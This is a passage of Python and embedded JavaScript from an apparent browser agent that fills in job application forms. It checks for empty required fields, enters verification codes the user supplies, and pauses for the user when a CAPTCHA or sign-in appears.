    return [...box.querySelectorAll('input[type=hidden]')].some(h => h.value);
  };
  const found = [];
  const groupsSeen = new Set();
  for (const doc of docs) {
    for (const el of doc.querySelectorAll(controls)) {
      const type = (el.getAttribute('type') || '').toLowerCase();
      if (['submit', 'button', 'reset', 'image', 'file'].includes(type) || el.disabled) continue;
      // e.g. the unlabelled required stub react-select renders while it has no value
      if (el.closest('[aria-hidden=true]')) continue;
      const press = pressOf(el);
      if (press) {
        const asked = headFor(el, pressBoxes(el));
        if ((pressRequired(el) || markedRequired(el) || starred(asked)) && press.some(shown) && !pressed(press).length) found.push(clean(asked));
        continue;
      }
      if (type === 'radio' || type === 'checkbox') {
        const key = el.name || el.id || labelOf(el, doc);
        if (groupsSeen.has(key)) continue;
        groupsSeen.add(key);
        const group = boxesOf(el, doc);
        const set = el.closest('fieldset');
        const legend = checkSet(el) && group.length > 1 ? setHead(checkSet(el))
                     : set && set.querySelector('legend') ? text(set.querySelector('legend')) : '';
        // A group is named by its question, not its first option (Lever: "English (ENG)", "Yes").
        const label = type === 'radio' || group.length > 1 ? (legend || headFor(el, group) || labelOf(el, doc))
                                                           : labelOf(el, doc);
        if (checkSet(el)) { if (group[0] !== el) continue; }
        const required = checkSet(el) && classRequired(checkSet(el).querySelector('[class*=question-title]')) || group.some(markedRequired) || starred(label) || (set && set.getAttribute('aria-required') === 'true');
        if (required && group.some(shown) && !group.some(g => g.checked)) found.push(clean(label));
        continue;
      }
      const combobox = el.getAttribute('role') === 'combobox';
      if (!shown(el) && !combobox) continue;
      const label = labelOf(el, doc);
      if (!markedRequired(el) && !starred(label)) continue;
      let empty;
      if (el.getAttribute('contenteditable') === 'true') empty = !el.textContent.trim();
      else if (el.closest('[class*=select__control]')) empty = !pickedInBox(el);
      else if (combobox && el.tagName === 'INPUT') empty = !el.value.trim() && !pickedInBox(el);
      else empty = !String(el.value || '').trim();
      if (empty) found.push(clean(label) || 'A required field with no label');
    }
  }
  return JSON.stringify([...new Set(found)]);
}"""


async def _empty_required_fields(browser_session) -> list[str]:
    """Labels of the required fields still empty on the focused page; [] if it can't be read."""
    return await _read_empty_required(browser_session) or []


async def _read_empty_required(browser_session) -> list[str] | None:
    """The same, but None when the page can't be read: with nobody watching, that isn't a form with nothing missing."""
    try:
        page, _ = await _focused_page(browser_session)
        labels = json.loads(await page.evaluate(_EMPTY_REQUIRED_JS))
    except Exception as exc:
        logger.debug("empty-field check failed: %s", exc)
        return None
    return [str(label)[:150] for label in labels if str(label).strip()][:25] if isinstance(labels, list) else None


# A button that sends the application, shown on the page (disabled counts: some forms enable it only once
# every required field is filled). Not a bare "Apply": a job ad has one of those before the form.
_SUBMIT_SHOWN_JS = r"""() => {
  const docs = [document];
  for (const frame of document.querySelectorAll('iframe')) {
    try { if (frame.contentDocument) docs.push(frame.contentDocument); } catch (e) {}
  }
  const sends = /\bsubmit\b|\bsend\b.*\bapplication\b/i;
  for (const doc of docs) {
    for (const el of doc.querySelectorAll('button, input[type=submit], [role=button]')) {
      const words = (el.value || el.textContent || el.getAttribute('aria-label') || '').trim();
      const style = doc.defaultView.getComputedStyle(el);
      const box = el.getBoundingClientRect();
      if (sends.test(words) && style.display !== 'none' && style.visibility !== 'hidden'
          && (box.width > 0 || box.height > 0)) return JSON.stringify(true);
    }
  }
  return JSON.stringify(false);
}"""


# After a submit the page didn't confirm: the site's request for a code it emailed the candidate (Greenhouse: "A
# verification code was sent to … enter the 8-character code to confirm you're a human"). The line that says it was
# sent, else one that asks for such a code; "" when there's neither.
_CODE_ASKED_JS = r"""() => {
  const docs = [document];
  for (const frame of document.querySelectorAll('iframe')) {
    try { if (frame.contentDocument) docs.push(frame.contentDocument); } catch (e) {}
  }
  const sent = /\bcode\b[^.]*\b(sent|emailed)\b|\b(sent|emailed)\b[^.]*\bcode\b/i;
  const asks = /\b(verification|security|confirmation|one[- ]time) code\b|confirm you'?re (a )?human/i;
  let found = '';
  for (const doc of docs) {
    const text = (doc.body && doc.body.innerText) || '';
    for (const line of text.split(/\n+/).map(l => l.trim()).filter(Boolean)) {
      if (sent.test(line)) return JSON.stringify(line.slice(0, 300));
      if (!found && asks.test(line)) found = line.slice(0, 300);
    }
  }
  return JSON.stringify(found);
}"""


async def _code_asked(browser_session) -> str:
    """The page's request for a code the site emailed the candidate (see _CODE_ASKED_JS); "" if none or unreadable."""
    try:
        page, _ = await _focused_page(browser_session)
        asked = json.loads(await page.evaluate(_CODE_ASKED_JS))
        return asked if isinstance(asked, str) else ""
    except Exception as exc:
        logger.debug("code check failed: %s", exc)
        return ""


# Where the emailed code goes: one box per character (Greenhouse: eight boxes of one character), else one field whose
# label, name or placeholder says code. Marks them data-windrush-code=0..n-1 and returns how many it found.
_CODE_BOXES_JS = r"""() => {
  const docs = [document];
  for (const frame of document.querySelectorAll('iframe')) {
    try { if (frame.contentDocument) docs.push(frame.contentDocument); } catch (e) {}
  }
  const skip = ['hidden', 'checkbox', 'radio', 'file', 'submit', 'button', 'email', 'password'];
  const inputs = [];
  for (const doc of docs) {
    for (const el of doc.querySelectorAll('input')) {
      const style = doc.defaultView.getComputedStyle(el);
      const box = el.getBoundingClientRect();
      if (!skip.includes(el.type) && !el.disabled && style.display !== 'none' && style.visibility !== 'hidden'
          && (box.width > 0 || box.height > 0)) inputs.push(el);
    }
  }
  let boxes = inputs.filter((el) => el.maxLength === 1);
  if (boxes.length < 4) {
    const says = (el) => /code/i.test([el.name, el.id, el.placeholder, el.getAttribute('aria-label') || '',
      el.getAttribute('autocomplete') || '', ...[...(el.labels || [])].map((l) => l.textContent)].join(' '));
    boxes = inputs.filter(says).slice(0, 1);
  }
  boxes.forEach((el, i) => el.setAttribute('data-windrush-code', String(i)));
  return JSON.stringify(boxes.length);
}"""

# Focus marked box __INDEX__ and select what it holds, so the next insertText replaces it.
_FOCUS_CODE_BOX_JS = r"""() => {
  const docs = [document];
  for (const frame of document.querySelectorAll('iframe')) {
    try { if (frame.contentDocument) docs.push(frame.contentDocument); } catch (e) {}
  }
  for (const doc of docs) {
    const el = doc.querySelector('[data-windrush-code="__INDEX__"]');
    if (el) { el.focus(); if (el.select) el.select(); return JSON.stringify(true); }
  }
  return JSON.stringify(false);
}"""

# What the marked boxes hold, in order.
_CODE_TYPED_JS = r"""() => {
  const docs = [document];
  for (const frame of document.querySelectorAll('iframe')) {
    try { if (frame.contentDocument) docs.push(frame.contentDocument); } catch (e) {}
  }
  const boxes = docs.flatMap((doc) => [...doc.querySelectorAll('[data-windrush-code]')]);
  boxes.sort((a, b) => Number(a.dataset.windrushCode) - Number(b.dataset.windrushCode));
  return JSON.stringify(boxes.map((el) => el.value).join(''));
}"""


async def _enter_code(browser_session, code: str) -> bool:
    """Type the code the user gave into the page's code box(es), one character a box when there's a box each
    (insertText, so React-controlled boxes take it like typing). True when the boxes then hold the code."""
    try:
        page, cdp_session = await _focused_page(browser_session)
        count = json.loads(await page.evaluate(_CODE_BOXES_JS))
        if not count:
            return False
        parts = list(code) if count > 1 else [code]
        for i, part in enumerate(parts[:count]):
            if json.loads(await page.evaluate(_FOCUS_CODE_BOX_JS.replace("__INDEX__", str(i)))) is not True:
                return False
            await _insert_text(browser_session, cdp_session, part)
        return str(json.loads(await page.evaluate(_CODE_TYPED_JS))).upper() == code.upper()
    except Exception as exc:
        logger.warning("couldn't enter the code: %s", exc)
        return False


async def _submit_button_shown(browser_session) -> bool:
    """Whether the focused page shows the button that sends the application; False if it can't be read."""
    try:
        page, _ = await _focused_page(browser_session)
        return json.loads(await page.evaluate(_SUBMIT_SHOWN_JS)) is True
    except Exception as exc:
        logger.debug("submit-button check failed: %s", exc)
        return False


async def _fill_again(browser_session, tried: dict[str, str], filled: set[str], empty: list[str],
                      profile: dict[str, str] | None = None) -> bool:
    """
    One more try at each required field still empty once the agent stops that it gave fill_fields a value for: DV
    Trading's Discipline ended up empty on one run though the agent had filled it. A value no option takes (School,
    without the user's university) fails again, harmlessly. A label two fields share is tried on each of them that's
    still empty: Cambridge Consultants' address "Country" stayed empty beside the phone's, which the agent filled.
    A field the agent never gave a value takes `profile`'s for its label (by question key), when there is one: the
    agent once left both "Country" fields blank on purpose.
    True when one took.
    """
    took = False
    profile = profile or {}
    for label in empty:
        value = next((v for t, v in tried.items() if _question_key(t) == _question_key(label)), None)
        if value is None:
            value = profile.get(_question_key(label)) or None
        if value is None:
            continue
        try:
            field = await form_widgets.find_by_label(browser_session, label)
            fields = [field] if field else await form_widgets.labelled_fields(browser_session, label)
            for field in fields:
                field = await field.open()
                if len(fields) > 1 and any(h.strip() for h in await field.held()):
                    continue        # the one of them the agent did fill
                ok, _ = await form_widgets.fill_field(field, value)
                logger.info("filled again after the agent: %r %s", label[:80], "took" if ok else "didn't take")
                if ok:
                    filled.add(label)
                    took = True
        except Exception as exc:
            logger.debug("filling %r again failed: %s", label[:60], exc)
    return took


# A consent or declaration under a short label: DV Trading's "Terms & Conditions", Catapult's "GDPR Statement".
# Not "confirm": "Confirm email" is a plain detail.
_CONSENT_WORDS = re.compile(r"\b(?:terms|conditions|consent\w*|privacy|gdpr|disclos\w*|declar\w*|acknowledg\w*|"
                            r"agree\w*|polic(?:y|ies)|statement)\b", re.I)


def _asks_something(label: str) -> bool:
    """Whether a field's label asks or states something (a question, a consent, a declaration) rather than naming
    a plain detail like "School" or "Country": it ends in "?", runs to six words or more, or names a consent. A
    widget's own words run on to the label (Lever's "Current location ✱No location found. Try entering …") don't count."""
    from .answers import clean_label        # answers imports agent, which imports this module
    label = clean_label(label).replace("*", "").strip()
    return label.endswith("?") or len(label.split()) >= 6 or bool(_CONSENT_WORDS.search(label))


async def _ask_left_over(browser_session, answerer: Answerer, asked: dict[str, dict], filled: set[str],
                         empty: list[str]) -> bool:
    """
    Put the required questions still empty that the agent never gave answer_questions (Catapult's demographic-data
    consent, on some runs) through the answerer, and fill in what it answers, so a saved answer isn't missed and the
    review lists the question. A plain field ("School", "Country") is the agent's to fill from the details it has;
    one it couldn't (DV Trading's School list has no UWE) is filled only from the user's own saved answer to that
    very field, never drafted or read from the profile. True when anything was asked.
    """
    asked_any = False
    for label in empty:
        plain = not _asks_something(label)
        if any(form_widgets.same_question(label, a["question"]) for a in asked.values()):
            continue
        try:
            found = (await _field_at(browser_session, None, label))[0]
            if not found:
                continue
            field, info = found
            question = {"question": label, "options": [], "max_length": info.get("maxLength"), **_takes(info),
                        "required": True}
            if info.get("details"):
                question["details"] = info["details"]
            if plain:
                question["saved_only"] = True
            if info["kind"] != form_widgets.TEXT:
                question["options"] = await form_widgets.read_options(field)
            result = (await answerer([question]))[0]
        except Exception as exc:
            logger.debug("asking the left-over question %r failed: %s", label[:60], exc)
            continue
        if plain and result["source"] != "saved":
            continue  # nothing saved for it: it stays one of the required fields left empty
        asked[_question_key(result["question"])] = result
        asked_any = True
        if result["source"] != "needs_you" and result["answer"]:
            ok, _ = await form_widgets.fill_field(field, result["answer"])
            if ok:
                filled.update({result["question"], info.get("group") or info.get("label") or ""})
    return asked_any


def _persona_words(persona) -> set[str]:
    """Every word and number in the persona's values, with each value's digits run together too (a phone
    number typed without spaces)."""
    words: set[str] = set()

    def walk(value):
        if isinstance(value, dict):
            for v in value.values():
                walk(v)
        elif isinstance(value, (list, tuple)):
            for v in value:
                walk(v)
        elif value is not None and not isinstance(value, bool):
            text = str(value).lower()
            words.update(re.findall(r"[a-z0-9]+", text))
            digits = re.sub(r"\D", "", text)
            if len(digits) >= 6:
                words.update({digits, digits[-10:]})
    walk(persona)
    return words


async def _answered_outside_tools(browser_session, tool_filled: set[str], persona: dict) -> list[str]:
    """'label: value' for each field holding an answer that didn't come through answer_questions or fill_fields:
    one the agent picked or typed itself. An applicant detail typed straight from the persona (a name, an email)
    isn't counted; a question, consent or declaration always is, and so is a ticked box. (A consent the agent
    clicked reads "checked", a word the user's own persona holds: it went unnoticed.)"""
    known = _persona_words(persona)
    out = []
    for field in await form_widgets.filled_fields(browser_session) or []:
        label, value = field["label"], field["value"]
        if any(t and form_widgets.same_question(label, t) for t in tool_filled):
            continue
        if not _asks_something(label) and value != "checked" and not field.get("ticked") \
                and set(re.findall(r"[a-z0-9]+", value.lower())) <= known:
            continue
        out.append(f"{label[:120] or 'A field with no label'}: {value[:80]}")
    return out[:25]


async def _receipt(browser_session, questions: list[dict], persona: dict, tool_filled: set[str], cv_name: str) -> list[dict]:
    """What the filled form holds, against what it should (verify.read_back), read off the page as it stands."""
    from . import verify        # it imports agent, which imports this module
    fields = await form_widgets.filled_fields(browser_session)
    if fields is not None and await _read_empty_required(browser_session) is None:
        fields = None
    text = await form_widgets.page_text(browser_session)
    uploads = [cv_name] if cv_name and re.search(r"\b(?:resume|résumé|cv)\b", text, re.I) else []
    return verify.read_back(fields, questions, persona, form_widgets.same_question, tool_filled, uploads, text)


def _with_empty_fields(notes: str, empty: list[str], left_blank: list[str] = (), self_answered: list[str] = ()) -> str:
    """The agent's notes, headed by the questions left blank for the candidate (answer_questions had no
    answer) and the required fields the page shows as still empty (one of those questions isn't repeated)."""
    blank_keys = [_question_key(q) for q in left_blank]
    empty = [label for label in empty
             if not any(k and (k in _question_key(label) or _question_key(label) in k) for k in blank_keys)]
    blocks = []
    if left_blank:
        blocks.append("Questions only you can answer (left blank):\n" + "\n".join(f"- {q}" for q in left_blank))
    if empty:
        blocks.append("Required fields still empty on the form:\n" + "\n".join(f"- {label}" for label in empty))
    if self_answered:
        blocks.append("Answers the agent chose itself, not from your saved answers or persona (check them):\n"
                      + "\n".join(f"- {item}" for item in self_answered))
    return "\n\n".join(blocks + [notes]).strip()


# Unattended runs (autopilot.py): once the form is filled, `decide` is shown what the fill left behind —
# {ready, error, notes, questions, empty} — and says whether to send it. Nobody reviews it in between.
Decider = Callable[[dict], Awaitable[bool]]

# When the send stops at a page wanting a code the site emailed the candidate, `ask_code` gets that page's line and
# the attempt (1, 2, …) and returns the code the user typed into Windrush, or None when none came. The code always
# comes from the user: the check is there to confirm a person is applying, so Windrush never fetches it itself,
# not even from a connected Gmail inbox.
CodeAsker = Callable[[str, int], Awaitable[str | None]]
_MAX_CODE_TRIES = 3


# ── Taking turns with the user ────────────────────────────────────────────────
# Some pages are the user's, never the agent's: a check that the visitor is a person (the agent getting past one
# would be automation beating a check made to stop it), a code the site sent them, a sign-in it can't get through.
# The agent pauses before its next step, the user deals with the page, and the agent carries on when they say so.
# The user can also pause it themselves. A check that the visitor is a person is spotted here, on every step, so
# the agent never gets to try it; the rest the agent hands over itself (hand_over_to_user).
TURN_HEADINGS = {
    "human_check": "The site wants to check you're a person",
    "sign_in": "The site wants you to sign in",
    "email_code": "The site sent you a code",
    "paused": "You paused the agent",
}
# How long a turn waits for the user before the run gives the job up (the form stays, unsent).
_TURN_WAIT_S = 15 * 60
# While it waits, the live view gets a tick this often: it shows how long, and keeps the stream's proxy from
# closing a connection that sends nothing (nginx gives /api/apply 600s).
_TURN_TICK_S = 30

# An unattended run in the user's own browser: their turn has come, with its kind (a TURN_HEADINGS key) and what
# the page wants. Resolves True once they're done and the agent may carry on, False to give the job up; it keeps its
# own time limit.
TurnWaiter = Callable[[str, str], Awaitable[bool]]


class HandOverParams(BaseModel):
    kind: Literal["human_check", "sign_in", "email_code"] = Field(
        description="human_check: a CAPTCHA or other check that you're a person; sign_in: a sign-in or account you "
                    "can't get through; email_code: a code sent to the candidate's email or phone")
    what: str = Field(description="What the page asks for, in a few words, e.g. 'an I'm not a robot box'")


# A check the page SHOWS: a widget with its answer still empty, or a challenge page. An invisible reCAPTCHA (the
# badge Greenhouse forms carry), a solved box, or a challenge frame kept hidden until it's needed is none.
_HUMAN_CHECK_JS = r"""
() => {
  const shown = el => {
    const r = el.getBoundingClientRect();
    if (r.width < 30 || r.height < 30) return false;
    for (let e = el; e; e = e.parentElement) {
      const s = getComputedStyle(e);
      if (s.display === 'none' || s.visibility === 'hidden' || Number(s.opacity) === 0) return false;
    }
    return true;
  };
  const answered = name => [...document.querySelectorAll(`textarea[name="${name}"], input[name="${name}"]`)]
    .some(f => f.value);
  for (const f of document.querySelectorAll('iframe')) {
    const src = f.src || '';
    if (!shown(f)) continue;
    if (/\/recaptcha\/(api2|enterprise)\/bframe/.test(src)) return 'a picture puzzle (reCAPTCHA)';
    if (/\/recaptcha\/(api2|enterprise)\/anchor/.test(src) && !/size=invisible/.test(src)
        && !answered('g-recaptcha-response')) return "an \"I'm not a robot\" box (reCAPTCHA)";
    if (/hcaptcha\.com/.test(src) && !answered('h-captcha-response')) return 'an hCaptcha check';
    if (/challenges\.cloudflare\.com/.test(src) && !answered('cf-turnstile-response')) return 'a Cloudflare check';
    if (/arkoselabs\.com|funcaptcha\.com/.test(src)) return 'a picture puzzle (Arkose)';
  }
  if (/^(just a moment|attention required|verifying you are human)/i.test(document.title.trim())
      || document.querySelector('#challenge-form, #challenge-running, #cf-challenge-running'))
    return 'a Cloudflare check';
  return '';
}
"""


async def _human_check(browser_session) -> str:
    """What check that the visitor is a person the agent's page shows, in a few words; '' when none (or unreadable)."""
    try:
        send, session_id = await form_widgets._tab(browser_session)
        result = await send.Runtime.evaluate(
            params={"expression": f"({_HUMAN_CHECK_JS})()", "returnByValue": True}, session_id=session_id)
        return str(result["result"].get("value") or "")
    except Exception as exc:
        logger.debug("couldn't look for a check that you're a person: %s", exc)
        return ""


async def _bring_to_front(browser_session) -> None:
    """Shows the agent's tab in the user's browser, so the page that wants them is the one in front."""
    try:
        _, cdp_session = await _focused_page(browser_session)
        await browser_session.cdp_client.send.Page.bringToFront(session_id=cdp_session.session_id)
    except Exception as exc:
        logger.debug("couldn't bring the agent's tab to the front: %s", exc)


class _Turns:
    """
    The run's turns. `want` asks for one, from the step callback or the agent's own tool: the agent pauses before
    its next step (browser-use waits between steps, so the wait isn't held to a step's time limit) and `pending` says
    what for, until the run's loop has the user take it (_users_turn), then `resume`s or `give_up`s.
    """
    def __init__(self):
        self.agent = None
        self.pending: tuple[str, str] | None = None

    def want(self, kind: str, detail: str) -> None:
        if self.pending is None and self.agent is not None:
            self.pending = (kind, " ".join(str(detail).split())[:200] or TURN_HEADINGS.get(kind, ""))
            self.agent.pause()

    def resume(self, note: str) -> None:
        """Carry on, telling the agent what happened (it reads it with its next step, as browser-use does after a
        CAPTCHA wait)."""
        self.pending = None
        self.agent.state.last_result = [*(self.agent.state.last_result or []), ActionResult(long_term_memory=note)]
        self.agent.resume()

    def give_up(self) -> None:
        self.pending = None
        self.agent.stop()


def _command(raw) -> tuple[dict | None, str]:
    """One instruction from the web app: a takeover input (JSON with a type) or a word."""
    try:
        parsed = json.loads(raw)
        if isinstance(parsed, dict) and "type" in parsed:
            return parsed, str(parsed["type"]).strip().lower()
    except (json.JSONDecodeError, TypeError):
        pass
    return None, str(raw).strip().lower()


def _drain(queue: asyncio.Queue) -> list:
    items = []
    while True:
        try:
            items.append(queue.get_nowait())
        except asyncio.QueueEmpty:
            return items


async def _users_turn(turns: _Turns, browser_session, shared: bool, commands: asyncio.Queue | None,
                      waiter: TurnWaiter | None, outcome: dict) -> AsyncGenerator[dict, None]:
    """
    The user's turn: what the page wants goes to them, and the agent carries on (turns.resume) once they say so.
    `commands` is the web app's instructions, when someone is watching: 'resume', 'skip', and takeover inputs onto
    the page (the hidden browser's live view). `waiter` is an unattended run's (see TurnWaiter). With neither, nobody
    can take the turn. Sets outcome["cancelled"] when the user skips the job here, or outcome["error"] when the run
    stops at the turn (the form stays, unsent).
    """
    kind, detail = turns.pending
    heading = TURN_HEADINGS.get(kind, "The agent needs you")
    if commands is None and waiter is None:
        # An unattended run in a browser nobody sees: the agent mustn't try it, and nobody else can.
        outcome["error"] = f"{heading[0].lower() + heading[1:]} ({detail}), which only you can do"
        turns.give_up()
        return
    if shared:
        await _bring_to_front(browser_session)
    reason = ("Do it in the Windrush browser, as you would on any site. The agent won't touch the page until you "
              "resume it." if shared else
              "Do it on the screenshot by clicking and typing. The agent won't touch the page until you resume it.")

    async def event(action: str) -> dict:
        return {"action": action, "screenshot": await _screenshot_b64(browser_session) or None, "blocked": True,
                "reason": reason, "done": False, "your_turn": True, "turn_kind": kind, "turn_detail": detail,
                # The hidden browser is taken over on its live view; the shared one in the user's own window.
                "interactive": not shared}

    yield await event(f"Your turn: {heading}" if detail == heading else
                      f"Your turn: {heading[0].lower() + heading[1:]} — {detail}")
    go = False
    if waiter is not None:
        try:
            go = await waiter(kind, detail)
        except Exception as exc:
            logger.warning("waiting for the user's turn failed: %s", exc)
    else:
        loop = asyncio.get_running_loop()
        started = loop.time()
        while True:
            left = _TURN_WAIT_S - (loop.time() - started)
            if left <= 0:
                break
            try:
                raw = await asyncio.wait_for(commands.get(), timeout=min(_TURN_TICK_S, left))
            except asyncio.TimeoutError:
                waited = int(loop.time() - started)
                yield await event(f"Your turn · waiting {waited // 60}:{waited % 60:02d}")
                continue
            cmd, word = _command(raw)
            if word == "resume":
                go = True
                break
            if word in ("skip", "cancel", "abort"):
                outcome["cancelled"] = True
                turns.give_up()
                return
            if word in ("pause", "submit", "done", "answers") or cmd is None and shared:
                # Not while it's the user's turn: the form isn't finished, and in their own browser they type there.
                yield await event("Resume the agent first: it hasn't finished the form")
                continue
            # The hidden browser: the user's input, replayed onto the page (what they type is never echoed).
            try:
                if cmd:
                    await _run_user_command(browser_session, cmd)
                else:
                    _, cdp_session = await _focused_page(browser_session)
                    await _insert_text(browser_session, cdp_session, str(raw))
                label = f"Executed: {word}" if cmd else "Typed it"
            except Exception as exc:
                logger.warning("input during the user's turn (%s) failed: %s", word if cmd else "text", exc)
                label = f"That didn't work ({exc}) — try again"
            yield await event(label)
    if go:
        turns.resume(f"The candidate took over for this ({heading[0].lower() + heading[1:]}: {detail}) and is done. "
                     "The page may have changed: look at it again and carry on with the form.")
        yield {"action": "Back to the agent", "screenshot": None, "blocked": False, "reason": None, "done": False,
               "your_turn": False}
    else:
        outcome["error"] = f"it waited for you and stopped: {heading[0].lower() + heading[1:]} ({detail})"
        turns.give_up()


async def _finish_unattended(decide: Decider, filled: dict, browser_session, llm, sensitive_data: dict | None,
                             secret: str, ask_code: CodeAsker | None = None) -> AsyncGenerator[dict, None]:
    """
    Send the filled form if `decide` says to, else leave it. The last event is done=True and carries the
    fill's results plus `form_screenshot` (the filled form, before anything is sent); when the submit agent
    ran, also `submit_attempted`, `submitted` (only if the page confirmed it), `submit_detail`, `code_asked` (the
    page's request for a code the site emailed the candidate, when it still wants one) and `confirm_screenshot`
    (the page after the click). With `ask_code`, a page that wants such a code waits for the user's: up to
    _MAX_CODE_TRIES codes are entered and the form sent again.
    """
    final = {"action": "Filled in; not sent", "screenshot": None, "blocked": False, "reason": None, "done": True,
             "submitted": False, "submit_attempted": False, **filled,
             "form_screenshot": await _screenshot_b64(browser_session)}
    try:
        send = await decide(filled)
    except Exception as exc:
        logger.warning("autopilot decision failed: %s", exc)
        send = False
    if send:
        yield {"action": "Submitting the application…", "screenshot": None, "blocked": False, "reason": None,
               "done": False}
        ok, detail = await _submit_with_agent(llm, browser_session, sensitive_data, secret)
        code = "" if ok else _redact(await _code_asked(browser_session), secret)
        tries = 0
        while code and ask_code is not None and tries < _MAX_CODE_TRIES:
            tries += 1
            yield {"action": "Waiting for the code the site emailed you", "screenshot": None, "blocked": False,
                   "reason": None, "done": False}
            given = await ask_code(code, tries)
            if not given:
                break
            yield {"action": "Entering your code and sending the application…", "screenshot": None, "blocked": False,
                   "reason": None, "done": False}
            if not await _enter_code(browser_session, given):
                detail = "Couldn't find where the code goes on the page."
                break
            ok, detail = await _submit_with_agent(llm, browser_session, sensitive_data, secret)
            code = "" if ok else _redact(await _code_asked(browser_session), secret)
        final.update(submit_attempted=True, submitted=ok, submit_detail=detail, code_asked=code,
                     confirm_screenshot=await _screenshot_b64(browser_session),
                     action="Application submitted" if ok else
                     "The site asked for a code it emailed you" if code else "Couldn't confirm the submission")
    yield final


async def apply_with_browser(
    job_url: str,
    cv_profile: dict,
    cover_letter: str,
    instruction_queue: asyncio.Queue,
    frame_queue: asyncio.Queue | None = None,
    job_email: str = "",
    job_password: str = "",
    cv_path: str = "",
    cover_letter_path: str = "",
    answerer: Answerer | None = None,
    decide: Decider | None = None,
    ask_code: CodeAsker | None = None,
    your_turn: TurnWaiter | None = None,
) -> AsyncGenerator[dict, None]:
    """
    Async generator: the browser-use agent fills the application, then the user reviews it and
    decides whether to submit (see module docstring). The CV and cover-letter PDFs are uploaded
    under the candidate's name ("Ada_Lovelace_CV.pdf"), not their stored ids. `answerer` answers the
    form's questions (answers.answer_questions); without one, every question is left for the user.
    With `decide` the run is unattended: there is no review, and `decide` says whether the filled form is
    sent (see _finish_unattended for what the last event then carries); `ask_code` gets the user's code when
    the site emails one before it takes the application (see CodeAsker). When the page wants something only the user
    can do (a check that they're a person, a sign-in, a code), the agent pauses for them (see _users_turn): someone
    watching sends 'resume' or 'skip' on `instruction_queue` ('pause' pauses it), and an unattended run in the user's
    own browser waits on `your_turn`; one nobody can see stops there, the form unsent.
    Yields dicts:
      { action, screenshot (base64|None), blocked (bool), reason (str|None), done (bool),
        interactive (bool, optional), submitted (bool, only on the final done event),
        your_turn (bool, optional: True while the agent waits for the user, with turn_kind and turn_detail),
        notes (str, only on the first review event: the agent's summary, "Needs your input" first),
        questions (list, only on the first review event: each question answer_questions answered,
                   with its answer and source) }
    The browser is always killed on exit — including when the client disconnects mid-run — unless it is the
    user's shared browser (shared_browser.cdp_url()): then only the agent's own tabs are closed, and the filled
    form stays open for the user unless it was sent or they cancelled it.
    """
    if not BROWSER_USE_AVAILABLE:
        yield {
            "action": "browser-use not installed — please rebuild the Docker image",
            "screenshot": None, "blocked": False, "reason": None, "done": True,
        }
        return

    yield {"action": "Browser agent starting…", "screenshot": None, "blocked": False, "reason": None, "done": False}

    llm = _make_browser_llm()
    shared_cdp = shared_browser.cdp_url()   # the user's own browser, when the agent works in it
    shared = bool(shared_cdp)
    # The user's tabs, left alone when the run ends (see _agent_tabs).
    users_tabs = await asyncio.to_thread(_page_targets, shared_cdp) if shared else set()
    agent_tabs: set[str] = set()   # every tab the agent has worked in
    form_tab: str | None = None    # the filled form, left open in the shared browser for the user to check and send
    turns = _Turns()
    # Who can take a turn: someone watching this run (the web app), or, unattended, the user at their own browser.
    can_hand_over = decide is None or (shared and your_turn is not None)
    browser_session = _browser_session()

    step_queue: asyncio.Queue = asyncio.Queue()

    async def on_step(browser_state, agent_output, step_number):
        if shared and browser_session.agent_focus_target_id:
            agent_tabs.add(browser_session.agent_focus_target_id)
        # A check that the visitor is a person is never the agent's to pass: it pauses here, before it acts.
        if turns.pending is None:
            check = await _human_check(browser_session)
            if check:
                turns.want("human_check", check)
        screenshot = getattr(browser_state, "screenshot", None)  # base64; None when use_vision=False
        if frame_queue is not None and screenshot:
            _push_frame(frame_queue, screenshot)
        goal = getattr(agent_output, "next_goal", "") or ""
        actions = getattr(agent_output, "action", None) or []
        action_str = _redact(str(goal or (actions[0] if actions else agent_output)), job_password)[:120]
        await step_queue.put({
            "action": f"Step {step_number}: {action_str}",
            "screenshot": screenshot,
            "blocked": False,
            "reason": None,
            "done": False,
        })

    scope = _credential_scope(job_url)
    sensitive_data = {scope: {"job_password": job_password}} if (job_password and scope) else None

    agent_task: asyncio.Task | None = None
    screencast_task: asyncio.Task | None = None
    upload_dir = ""
    asked: dict[str, dict] = {}   # question key → its latest answer, filled in by answer_questions
    tool_filled: set[str] = set()  # labels of the fields our tools filled
    tool_tried: dict[str, str] = {}  # label → the value fill_fields was given for it
    _register_secret(job_password)  # masked in logs until the finally below
    try:
        if shared:
            # A tab of its own, in focus before the agent starts: browser-use otherwise starts in the first open
            # tab, which is the user's. start() connects once; agent.run() finds it connected.
            try:
                agent_tab = await asyncio.to_thread(shared_browser.open_tab, shared_cdp)
                agent_tabs.add(agent_tab)
                await browser_session.start()
                await browser_session.get_or_create_cdp_session(agent_tab, focus=True)
            except Exception as exc:
                logger.warning("couldn't open a tab in the shared browser: %s", exc)
                yield {"action": "Couldn't open a tab in your browser — is the Windrush browser open?",
                       "screenshot": None, "blocked": False, "reason": None, "done": True}
                return
        # Named copies for the upload, removed in the finally below.
        upload_dir = tempfile.mkdtemp(prefix="windrush-apply-")
        cv_upload = _named_copy(cv_path, upload_dir, upload_name(cv_profile, "CV"))
        letter_upload = _named_copy(cover_letter_path, upload_dir, upload_name(cv_profile, "Cover Letter"))
        task = _build_task(job_url, cv_profile, cover_letter, job_email, job_password, cv_upload, letter_upload,
                           can_hand_over=can_hand_over)
        agent = Agent(
            task=task,
            llm=llm,
            browser_session=browser_session,
            register_new_step_callback=on_step,
            use_vision=False,
            available_file_paths=[path for path in (cv_upload, letter_upload) if path],
            tools=_apply_tools(cover_letter, browser_session, answerer, asked, tool_filled, tool_tried,
                               turns if can_hand_over else None),
            sensitive_data=sensitive_data,
            # The judge LLM call grades the run from the RAW step history, which browser-use does not
            # redact — e.g. an evaluate() that reads the form back carries the typed password. We
            # rely on the agent's own is_successful(), so the judge only costs a call and leaks.
            use_judge=False,
            # Open the job page before step 1. browser-use's own directly_open_url guesses the URL
            # from the task text and gives up when it sees more than one URL-like string — which a
            # persona's LinkedIn/GitHub links or a cover letter mentioning "ASP.NET" always trigger.
            initial_actions=[{"navigate": {"url": job_url, "new_tab": False}}],
        )
        turns.agent = agent
        agent_task = asyncio.create_task(agent.run(max_steps=_MAX_FILL_STEPS))
        if frame_queue is not None:
            screencast_task = asyncio.create_task(_cdp_screencaster(browser_session, frame_queue))

        # Stream step events while the agent fills the form
        loop = asyncio.get_running_loop()
        deadline = loop.time() + _UNATTENDED_FILL_S if decide is not None else None
        timed_out = False
        turn_error = ""          # why the run stopped at a turn the user didn't take
